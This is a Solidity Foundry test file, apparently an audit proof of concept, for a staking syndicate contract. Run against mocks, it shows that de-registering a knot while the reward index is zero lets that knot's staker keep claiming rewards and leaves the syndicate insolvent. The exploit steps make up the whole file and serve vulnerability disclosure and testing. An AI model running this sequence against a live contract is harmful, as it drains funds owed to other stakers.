// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "./Defaults.sol";
import { MockERC20 } from "contracts/testing/MockERC20.sol";
import { SyndicateMock } from "contracts/testing/syndicate/SyndicateMock.sol";

/// A-S09 / D-01: a knot de-registered while accumulatedETHPerFreeFloatingShare == 0 gets snapshot 0, and
/// _getCorrectAccumulatedETHPerFreeFloatingShareForBLSPublicKey falls back to the live global index, so its
/// stakers (whose shares were removed from totalFreeFloatingShares) keep claiming -> syndicate insolvent.
contract SyndicateDeregZeroSnapshotTest is Defaults {
    address attacker;
    address victim;
    address anyone;

    function _setup() internal returns (SyndicateMock syndicate) {
        MockERC20 sETH;
        (syndicate, sETH) = _deployDefaults();
        attacker = makeAddr("attacker");
        victim = makeAddr("victim");
        anyone = makeAddr("anyone");
        vm.startPrank(accountOne);
        sETH.transfer(attacker, 12 ether);
        sETH.transfer(victim, 12 ether);
        vm.stopPrank();

        // routine op: owner registers a second knot
        vm.prank(admin);
        syndicate.registerKnotsToSyndicate(getBytesArrayFromBytes(blsPubKeyTwo));

        // attacker stakes on knot one before any rewards (index == 0)
        vm.startPrank(attacker);
        sETH.approve(address(syndicate), 12 ether);
        syndicate.stake(getBytesArrayFromBytes(blsPubKeyOne), getUint256ArrayFromValues(12 ether), attacker);
        vm.stopPrank();

        vm.startPrank(victim);
        sETH.approve(address(syndicate), 12 ether);
        syndicate.stake(getBytesArrayFromBytes(blsPubKeyTwo), getUint256ArrayFromValues(12 ether), victim);
        vm.stopPrank();
    }

    function _rewardsAndClaims(SyndicateMock syndicate) internal returns (uint256 harm, uint256 value) {
        // 10 ETH of EIP1559 rewards: plain ETH transfer
        vm.deal(address(this), 10 ether);
        (bool ok,) = address(syndicate).call{value: 10 ether}("");
        require(ok);
        value = 10 ether;

        vm.prank(victim);
        syndicate.claimAsStaker(victim, getBytesArrayFromBytes(blsPubKeyTwo));

        vm.prank(attacker);
        syndicate.claimAsStaker(attacker, getBytesArrayFromBytes(blsPubKeyOne));

        // allocate collateralized SLOT earnings for knots still in the syndicate
        vm.prank(anyone);
        syndicate.batchUpdateCollateralizedSlotOwnersAccruedETH(getBytesArrayFromBytes(blsPubKeyOne, blsPubKeyTwo));

        uint256 owed = syndicate.accruedEarningPerCollateralizedSlotOwnerOfKnot(blsPubKeyTwo, accountFour)
            - syndicate.claimedPerCollateralizedSlotOwnerOfKnot(blsPubKeyTwo, accountFour);
        if (!syndicate.isNoLongerPartOfSyndicate(blsPubKeyOne)) {
            owed += syndicate.accruedEarningPerCollateralizedSlotOwnerOfKnot(blsPubKeyOne, accountTwo)
                - syndicate.claimedPerCollateralizedSlotOwnerOfKnot(blsPubKeyOne, accountTwo);
        }
        uint256 bal = address(syndicate).balance;
        harm = owed > bal ? owed - bal : 0;
        emit log_named_uint("attackerReceived", attacker.balance);
        emit log_named_uint("collateralOwed", owed);
        emit log_named_uint("syndicateBalance", bal);
    }

    function test_deregZeroSnapshot_overclaim() public {
        SyndicateMock syndicate = _setup();
        // routine op: owner de-registers knot one before any free floating accrual
        vm.prank(admin);
        syndicate.deRegisterKnots(getBytesArrayFromBytes(blsPubKeyOne));
        assertEq(syndicate.lastAccumulatedETHPerFreeFloatingShare(blsPubKeyOne), 0);

        (uint256 harm,) = _rewardsAndClaims(syndicate);
        assertEq(attacker.balance, 5 ether); // claimed full free-floating pot despite de-registration
        assertGt(harm, 0);
        emit log_named_uint("HARM", harm);
    }

    function test_deregZeroSnapshot_control() public {
        SyndicateMock syndicate = _setup();
        // no de-registration
        (uint256 harm,) = _rewardsAndClaims(syndicate);
        assertEq(harm, 0);
        emit log_named_uint("HARM", harm);
    }

    function test_deregZeroSnapshot_defaults() public {
        SyndicateMock syndicate = _setup();
        vm.prank(admin);
        syndicate.deRegisterKnots(getBytesArrayFromBytes(blsPubKeyOne));
        (uint256 harm, uint256 value) = _rewardsAndClaims(syndicate);
        assertGt(harm, 0);
        emit log_named_uint("HARM", harm);
        emit log_named_uint("VALUE", value);
    }
}
